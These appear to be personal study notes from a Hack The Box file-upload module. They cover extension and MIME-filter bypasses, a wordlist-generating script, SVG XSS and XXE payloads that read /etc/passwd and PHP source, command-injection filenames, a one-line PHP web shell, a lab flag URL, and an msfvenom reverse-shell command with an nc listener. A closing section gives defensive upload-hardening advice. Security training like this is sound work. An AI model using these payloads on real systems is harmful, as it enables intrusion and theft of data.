

![[Pasted image 20260605162415.png]]

---
# **Extension Filtering**

## `Whitelist Bypass`

Whitelists usually wait to see a special extension in a file, but not a the end   
this could work :**`bash.jpg.php`** 

This regex cover is stricter and prevent double extension.
```php
if (!preg_match('/^.*\.(jpg|jpeg|png|gif)$/', $fileName))
```
## `Whitelist Characters injection bypass`

![[Pasted image 20260604224326.png]]
exemple : `shell.php%00.jpg`

> Script to generate character injection list
```bash
for char in '%20' '%0a' '%00' '%0d0a' '/' '.\\' '.' '…' ':'; do
	for ext in '.php' '.phps' '.jpeg.php' '.jpg.php' '.png.php' '.php3' '.php4' '.php5' '.php7' '.php8' '.pht' '.phar' '.phpt' '.pgif' '.phtml' '.phtm' '.php%00.gif' '.php\x00.gif' '.php%00.png' '.php\x00.png' '.php%00.jpg' '.php\x00.jpg' '.inc' ; do
		echo "bash$char$ext.jpg" >> wordlist.txt
		echo "bash$ext$char.jpg" >> wordlist.txt
		echo "bash.jpg$char$ext" >> wordlist.txt
		echo "bash.jpg$ext$char" >> wordlist.txt
	done
done
```
---
# **Content / Type Filtering**

There are two common methods for validating the file content: `Content-Type Header` or `File Content`

![[Pasted image 20260605162610.png]]

We may start by fuzzing the Content-Type header with SecLists' [Content-Type Wordlist](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt) through Burp

> Filter a list with only a certain `Type` :
```shell
cat web-all-content-types.txt | grep 'image/' > image-content-types.txt
```

**Note:** A file upload HTTP request has two Content-Type headers, one for the attached file (at the bottom), and one for the full request (at the top). We usually need to modify the file's Content-Type header, but in some cases the request will only contain the main Content-Type header (e.g. if the uploaded content was sent as `POST` data), in which case we will need to modify the main Content-Type header.

# MIME-Type / Signature Filtering

This is usually done by inspecting the first few bytes of the file's content, which contain the [File Signature](https://en.wikipedia.org/wiki/List_of_file_signatures) or [Magic Bytes](https://web.archive.org/web/20240522030920/https://opensource.apple.com/source/file/file-23/file/magic/magic.mime).

For example, if a file starts with (`GIF87a` or `GIF89a`), this indicates that it is a `GIF`
![[Pasted image 20260605224238.png]]

![[Pasted image 20260605224338.png]]

> Tricking with `GIF8` mime-type
![[Pasted image 20260605224412.png]]

# SVG Injection with File Upload

XSS attacks can also be carried with `SVG` images, along with several other attacks. `Scalable Vector Graphics (SVG)`
```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"> <svg xmlns="http://www.w3.org/2000/svg" version="1.1" width="1" height="1"> <rect x="1" y="1" width="1" height="1" fill="green" stroke="black" /> <script type="text/javascript">alert(window.origin);</script> </svg>
```

### XXE - Read System File
The following example can be used for an SVG image that leaks the content of `/etc/passwd`
```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]> <svg>&xxe;</svg>
```

### XXE - Read Application Source Code
To use XXE to **read source** code in PHP web applications, we can use the following payload in our SVG image:
```xml
<?xml version="1.0" encoding="UTF-8"?> <!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]> <svg>&xxe;</svg>
```
### Injections in File Name

#### Remote Code Execution
`file$(whoami).jpg`
``file`whoami`.jpg``
`file.jpg||whoami`

and then the web application attempts to move the uploaded file with an OS command (e.g. `mv file /tmp`), then our file name would inject the `whoami` command, which would get executed, leading to remote code execution.

#### XSS
Similarly, we may use an XSS payload in the file name (e.g. `<script>alert(window.origin);</script>`)

#### SQLI
 We may also inject an SQL query in the file name (e.g. `file';select+sleep(5);--.jpg`), which may lead to an SQL injection if the file name is insecurely used in an SQL query.

---
## Upload Directory Disclosure

In some file upload forms, like a feedback form or a submission form, we may not have access to the link of our uploaded file and may not know the uploads directory. In such cases, we may utilize fuzzing to look for the uploads directory or even use other vulnerabilities (e.g., LFI/XXE) to find where the uploaded files are by reading the web applications source code, as we saw in the previous section. 

Another method we can use to disclose the uploads directory is through forcing error messages, as they often reveal helpful information for further exploitation. One attack we can use to cause such errors is uploading a file with a name that already exists or sending two identical requests simultaneously. This may lead the web server to show an error that it could not write the file, which may disclose the uploads directory. We may also try uploading a file with an overly long name (e.g., 5,000 characters). If the web application does not handle this correctly, it may also error out and disclose the upload directory.

Similarly, we may try various other techniques to cause the server to error out and disclose the uploads directory, along with additional helpful information.

---
# **Ressources Part**

## Reverse shell

| Link                                                                    | Techno |
| ----------------------------------------------------------------------- | ------ |
| [php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell) | PHP    |
| []()                                                                    |        |
| []()                                                                    |        |
| []()                                                                    |        |
## Web shell

> This one is the basic **php webshell**
```php
<?php system($_REQUEST['cmd']); ?>
```

| Link                                                                            | Techno            |
| ------------------------------------------------------------------------------- | ----------------- |
| [Web-Shells](https://github.com/danielmiessler/SecLists/tree/master/Web-Shells) | multi techno list |
| [phpbash](https://github.com/Arrexel/phpbash)                                   | PHP               |
|                                                                                 |                   |
| []()                                                                            |                   |
## File Extension Lists

- [web-extensions.tx](https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt)
- [PHP extensions.lst](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst)
- [Extension.asp]([https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP"))

---
# Lab exemple

1. HTB
##### The above server employs Client-Side, Blacklist, Whitelist, Content-Type, and MIME-Type filters to ensure the uploaded file is an image. Try to combine all of the attacks you learned so far to bypass these filters and upload a PHP file and read the flag at "/flag.txt"

answer :

![[Pasted image 20260606132926.png]]

![[Pasted image 20260606132942.png]]

http://154.57.164.66:30354/profile_images/bash.jpg.phar?cmd=cat+/flag.txt

---
# Preventing File Upload Vulnerabilities

## Extension Validation

While whitelisting extensions is always more secure, as we have seen previously, it is recommended to use both by whitelisting the allowed extensions and blacklisting dangerous extensions. This way, the blacklist list will prevent uploading malicious scripts if the whitelist is ever bypassed (e.g. `shell.php.jpg`). The following example shows how this can be done with a PHP web application, but the same concept can be applied to other frameworks:

![[Pasted image 20260607202916.png]]

## Content Validation

The following example shows us how we can validate the file extension through whitelisting, and validate both the File Signature and the HTTP Content-Type header, while ensuring both of them match our expected file type:

![[Pasted image 20260607203031.png]]

## Upload Disclosure

Another thing we should avoid doing is disclosing the uploads directory or providing direct access to the uploaded file. It is always recommended to hide the uploads directory from the end-users and only allow them to download the uploaded files through a download page.

We may write a `download.php` script to fetch the requested file from the uploads directory and then download the file for the end-user. This way, the web application hides the uploads directory and prevents the user from directly accessing the uploaded file. This can significantly reduce the chances of accessing a maliciously uploaded script to execute code.

If we utilize a download page, we should ensure that the `download.php` script enforces strict authorization checks and path validation. The server must verify that the requested file is owned by, or accessible to, the authenticated user to prevent Insecure Direct Object Reference (IDOR) vulnerabilities. To defend against Local File Inclusion (LFI), the script should avoid using unvalidated or unsanitized user input in file paths and enforce a strict allowlist of accessible files and directories.

Additionally, users should not have direct access to the uploads directory. Any direct requests to this directory should return a `403 Forbidden` response. Instead, files should be served through the controlled script using security-focused HTTP headers such as:

- `Content-Disposition`: Used to specify how the content should be displayed in the browser. Setting it to `attachment` instructs the browser to download the file rather than render it inline.
- `Content-Type`: Specifies the MIME type of the file, ensuring that the browser knows how to handle the file content appropriately.
- `X-Content-Type-Options: nosniff`: Prevents the browser from MIME-type sniffing, which helps mitigate security risks by ensuring that the browser adheres strictly to the specified `Content-Type`.

In addition to restricting the uploads directory, we should also randomize the names of the uploaded files in storage and store their "sanitized" original names in a database. When the `download.php` script needs to download a file, it fetches its original name from the database and provides it at download time for the user. This way, users will neither know the uploads directory nor the uploaded file name. We can also avoid vulnerabilities caused by injections in the file names, as we saw in the previous section.

Another thing we can do is store the uploaded files in a separate server or container. If an attacker can gain remote code execution, they would only compromise the uploads server, not the entire back-end server. Furthermore, web servers can be configured to prevent web applications from accessing files outside their restricted directories by using configurations like (`open_basedir`) in PHP.

#### Tips

- Limit file size
- Update any used libraries
- Scan uploaded files for malware or malicious strings
- Utilize a Web Application Firewall (WAF) as a secondary layer of protection

---
## TODO

1. msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw > reverse.php
    
2. nc -lvnp OUR_PORT

